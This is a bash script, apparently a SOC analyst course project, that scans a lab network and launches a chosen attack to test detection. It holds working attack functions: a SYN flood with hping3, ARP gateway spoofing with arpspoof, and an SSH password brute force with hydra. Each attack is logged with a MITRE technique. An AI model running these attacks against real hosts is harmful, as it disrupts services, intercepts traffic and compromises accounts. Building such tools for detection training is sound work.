#!/bin/bash
# ==========================================================
# Project : Checker
# Course  : SOC Analyst (NX220)
# Student : Albachu 
# ==========================================================



# ---- Attack descriptions (shown when an attack is listed or chosen) ----
declare -A ATTACK_DESCRIPTIONS=(
    ["attack_syn_flood"]="SYN flood - sends TCP SYN packets to overwhelm a service (denial of service)."
    ["attack_arp_poison"]="ARP poisoning - impersonates the gateway to intercept traffic (man-in-the-middle)."
    ["attack_ssh_bruteforce"]="SSH brute force - tries multiple passwords against SSH login (credential attack)."
)


# MITRE ATT&CK technique and severity level for each attack - used
# both in the attack menu (2.2) and in every log entry (section 03),
# so the SOC manager can cross-reference logged attacks against the
# team's detections by industry-standard technique classification.
declare -A ATTACK_MITRE=(
    ["attack_syn_flood"]="T1498"
    ["attack_arp_poison"]="T1557"
    ["attack_ssh_bruteforce"]="T1110"
)

declare -A ATTACK_SEVERITY=(
    ["attack_syn_flood"]="High"
    ["attack_arp_poison"]="High"
    ["attack_ssh_bruteforce"]="Medium"
)


# Ordered list of attack names - fixes the menu numbering (1,2,3...),
# since the ATTACK_DESCRIPTIONS associative array has no guaranteed order.
ATTACK_NAMES=("attack_syn_flood" "attack_arp_poison" "attack_ssh_bruteforce")



# ---- Attack 1: SYN flood (denial of service) ----
# Sends a limited number of TCP SYN packets to port 80 with Hping3.
attack_syn_flood() {
    local target="$1"
    hping3 -S -p 80 -c 50 -i u10000 "$target"
}


# ---- Attack 2: ARP poisoning (man-in-the-middle) ----
# Impersonates the gateway to the target for a limited time with Arpspoof.
attack_arp_poison() {
    local target="$1"
    local gateway
    gateway=$(ip route | awk '/default/ {print $3}')

    trap 'echo 0 > /proc/sys/net/ipv4/ip_forward' EXIT

    echo 1 > /proc/sys/net/ipv4/ip_forward
    timeout 20 arpspoof -i eth1 -t "$target" "$gateway"

    trap - EXIT
    echo 0 > /proc/sys/net/ipv4/ip_forward
}


# ---- Attack 3: SSH brute force (credential attack) ----
# Tries a small password list against SSH with Hydra.
attack_ssh_bruteforce() {
    local target="$1"
    local wordlist="/tmp/checker_passwords.txt"
    printf '%s\n' "123456" "password" "admin" "toor" > "$wordlist"
    hydra -l admin -P "$wordlist" -t 4 -f "ssh://$target"
    rm -f "$wordlist"
}



# ---- Section 2.1: Discover live IP addresses on the lab network ----

# Reads Kali's own network (CIDR) off the eth1 interface automatically.
get_network_range() {
    ip -o -f inet addr show eth1 | awk '{print $4}'
}

# Runs an ARP-based host discovery scan and stores the live IPs found
# in the global array LIVE_HOSTS, so later sections can reuse them.
discover_hosts() {
    local network
    network=$(get_network_range)

    echo "[+] Scanning lab network: $network"
    LIVE_HOSTS=()
    while read -r ip; do
        LIVE_HOSTS+=("$ip")
    done < <(nmap -sn -PR "$network" | awk '/Nmap scan report/ {print $NF}' | tr -d '()')

    echo "[+] Live addresses found:"
    printf '  - %s\n' "${LIVE_HOSTS[@]}"
}



# ---- Section 2.2: Show the list of attacks with their descriptions ----
show_attack_menu() {
    echo "[+] Available attacks:" >&2
    local i=1
    for name in "${ATTACK_NAMES[@]}"; do
    echo "  $i) ${ATTACK_DESCRIPTIONS[$name]} [MITRE: ${ATTACK_MITRE[$name]} | Severity: ${ATTACK_SEVERITY[$name]}]" >&2
        ((i++))
    done
}


# ---- Section 2.3 + 2.4: Let the user choose an attack (or random), ----
# ---- and stop the program with a clear error on invalid input.      ----
# Returns (echoes) the chosen attack's function name.
choose_attack() {
    show_attack_menu
    local choice
    read -p "Choose an attack by number (1-${#ATTACK_NAMES[@]}), or 'r' for random: " choice

    local selected

    if [[ "$choice" =~ ^[Rr]$ ]]; then
        local random_index=$((RANDOM % ${#ATTACK_NAMES[@]}))
        selected="${ATTACK_NAMES[$random_index]}"
    else
        if ! [[ "$choice" =~ ^[0-9]+$ ]] || (( choice < 1 || choice > ${#ATTACK_NAMES[@]} )); then
            echo "[!] Invalid choice: '$choice'. Exiting." >&2
            exit 1
        fi
        local index=$((choice - 1))
        selected="${ATTACK_NAMES[$index]}"
    fi

    echo "[+] You chose: ${ATTACK_DESCRIPTIONS[$selected]}" >&2
    echo "$selected"
}


# ---- Section 2.5: Let the user choose a target IP (manual or random), ----
# ---- restricted to the addresses discovered in section 2.1.           ----
# Returns (echoes) the chosen target IP.
choose_target() {
    if (( ${#LIVE_HOSTS[@]} == 0 )); then
    echo "[!] No live hosts found on the network. Exiting." >&2
    exit 1
    fi

    echo "[+] Discovered addresses:" >&2
    printf '  - %s\n' "${LIVE_HOSTS[@]}" >&2

    local target
    read -p "Enter a target IP from the list above, or 'r' for random: " target

    if [[ "$target" =~ ^[Rr]$ ]]; then
        local random_index=$((RANDOM % ${#LIVE_HOSTS[@]}))
        echo "${LIVE_HOSTS[$random_index]}"
        return
    fi

    local found=0
    for ip in "${LIVE_HOSTS[@]}"; do
        if [[ "$ip" == "$target" ]]; then
            found=1
            break
        fi
    done

    if (( found == 0 )); then
        echo "[!] Invalid choice: '$target'. Exiting." >&2
        exit 1
    fi

    echo "$target"
}


# ---- Section 03: Log every chosen attack to /var/log.   ----
# ---- Each entry records the attack type, time and target IP. ----
LOG_FILE="/var/log/checker.log"

# Short, human-readable labels for each attack (used only in the log,
# separate from ATTACK_DESCRIPTIONS which holds the full menu text).
declare -A ATTACK_LABELS=(
    ["attack_syn_flood"]="SYN flood"
    ["attack_arp_poison"]="ARP poisoning"
    ["attack_ssh_bruteforce"]="SSH brute force"
)

log_attack() {
    local attack_name="$1"
    local target="$2"
    local timestamp
    timestamp=$(date '+%Y-%m-%d %H:%M:%S')

    echo "[$timestamp] Attack: ${ATTACK_LABELS[$attack_name]} | MITRE: ${ATTACK_MITRE[$attack_name]} | Severity: ${ATTACK_SEVERITY[$attack_name]} | Target: $target" >> "$LOG_FILE"
}


# ---- Main execution flow - ties every section together. ----
main() {
    discover_hosts

    local attack_name
    attack_name=$(choose_attack) || exit 1

    local target
    target=$(choose_target) || exit 1

    log_attack "$attack_name" "$target"

    "$attack_name" "$target"
}

# Only run main automatically when the script is executed directly
# (./checker.sh or bash checker.sh) - not when it is sourced for testing.
if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    main
fi

